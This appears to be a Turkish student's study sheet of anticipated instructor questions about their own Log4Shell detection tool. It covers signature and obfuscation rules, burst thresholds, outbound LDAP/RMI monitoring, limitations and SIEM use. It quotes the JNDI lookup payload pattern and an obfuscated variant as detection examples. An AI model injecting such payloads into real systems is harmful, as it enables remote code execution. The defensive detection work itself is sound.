# Olası Eğitmen Soruları ve Cevapları

> Yönerge: "Her satırı savunabilmeniz beklenir ve sunumda sorulur." Bu dosya
> kendi kodunu anlaman içindir — ezber değil, **anlayarak** çalış.

### S1. Log4Shell tam olarak nasıl çalışıyor?
Log4j, loglanan metindeki `${...}` "lookup" ifadelerini yorumluyordu.
`${jndi:ldap://sunucu/x}` görünce JNDI üzerinden o LDAP sunucusuna bağlanıp
dönen referanstaki Java sınıfını indirip **çalıştırıyordu** → RCE. Payload
genelde `User-Agent` / `X-Api-Version` gibi mutlaka loglanan bir alana konur.

### S2. Neden 4 kural, neden bu karışım?
Yönerge en az 3 (biri imza, biri davranış/eşik) istiyor. Tek kural kusursuz
değil: imza gizlemeyle atlatılır, eşik yavaş saldırıyı kaçırır, davranış
standart dışı portu kaçırır. Dördü **katmanlı** çalışıp birbirinin açığını
kapatıyor. Bu, projenin "atlatma" felsefesinin kod karşılığı.

### S3. `jndi_signature` ile `jndi_obfuscation` farkı ne?
- `signature`: metinde **açık** `${jndi:...}` var mı (bir kez URL-decode sonrası).
- `obfuscation`: açık jndi **yok** ama `${lower:}`, `${::-}`, URL-encode gibi
  gizleme var ve **normalize edilince** jndi çıkıyor. İkincisi atlatma varyantları
  için. `elif` mantığıyla aynı satır iki kez sayılmaz.

### S4. `normalize_log4j` ne yapıyor, neden regex yerine token temizliği?
URL-decode (bir/iki kez) yapıp Log4j lookup belirteçlerini (`${lower:` vb.) ve
süslü parantezleri siliyor; böylece `${${lower:j}ndi:...}` → `jndi:...` olup
yakalanıyor. Token temizliği **öngörülebilir**; tek bir karmaşık regex yerine
davranışı net ve test edilebilir. (Testlerde ilk regex yaklaşımı url-encoded
durumda jndi'yi yanlışlıkla siliyordu; token yöntemi bunu düzeltti.)

### S5. `jndi_burst` eşiği neden 5/60sn? Yanlış pozitif riski?
Log4Shell taraması saniyede çok istek atar; 60 sn'de 5 makul bir "tarama"
sinyali. Düşürürsek meşru trafikte yanlış alarm artar. Bu yüzden önemi
**medium** — tek başına suçlayıcı değil, imza/callback ile birlikte anlam kazanır.

### S6. `outbound_ldap_rmi` neden en yüksek önem (critical)?
Çünkü bu, sömürünün **başarılı** olduğunun kanıtı: uygulama gerçekten dışarı
LDAP/RMI çağrısı yapmış. HTTP imzası atlatılsa bile bu davranış kalır →
en dayanıklı kural. Port listesine (389/636/1389/1099…) ve sürecin `java`
olmasına bakar.

### S7. Temiz veride `${total}` neden alarm üretmiyor?
`has_literal_jndi` sadece `${...jndi` arıyor; `${total}` eşleşmiyor.
`resolves_to_jndi` da normalize sonrası "jndi" aramadığı için False.
Testte `test_benign_dollar_brace_is_not_jndi` bunu doğruluyor.

### S8. Aracın sınırları ne? (bilinçli zayıflıklar)
- TLS içindeki payload'u göremez (log tabanlı).
- Standart dışı callback portu `outbound` kuralını kaçırabilir.
- Eşik altı çok yavaş tarama `burst`'ü kaçırır (ama imza yakalar).
Bunları README "Bilinen sınırlamalar" ve docs/04'te açıkça yazdım — v2 yama
fikirleri de orada.

### S9. Arayüz (NullForge) tespit mantığını tekrar mı yazıyor?
Hayır. `nullforge_gui.py`, `detector.run_detection()`'ı **import edip** çağırıyor.
Mantık tek yerde (detector.py); arayüz sadece sunum katmanı. Böylece komut satırı
ve panel hep aynı sonucu verir.

### S10. Bunu gerçek bir SOC'ta nasıl kullanırdın?
Erişim loglarını (ters proxy/WAF) ve NetFlow/Zeek conn.log'u canlı besler,
alarmları JSON olarak bir SIEM'e (ör. Loki/Elastic) gönderirdim. Kurallar
Sigma'ya çevrilebilir (bonus). Kalıcı önlem yine: Log4j güncelleme + giden
bağlantı kısıtlama.
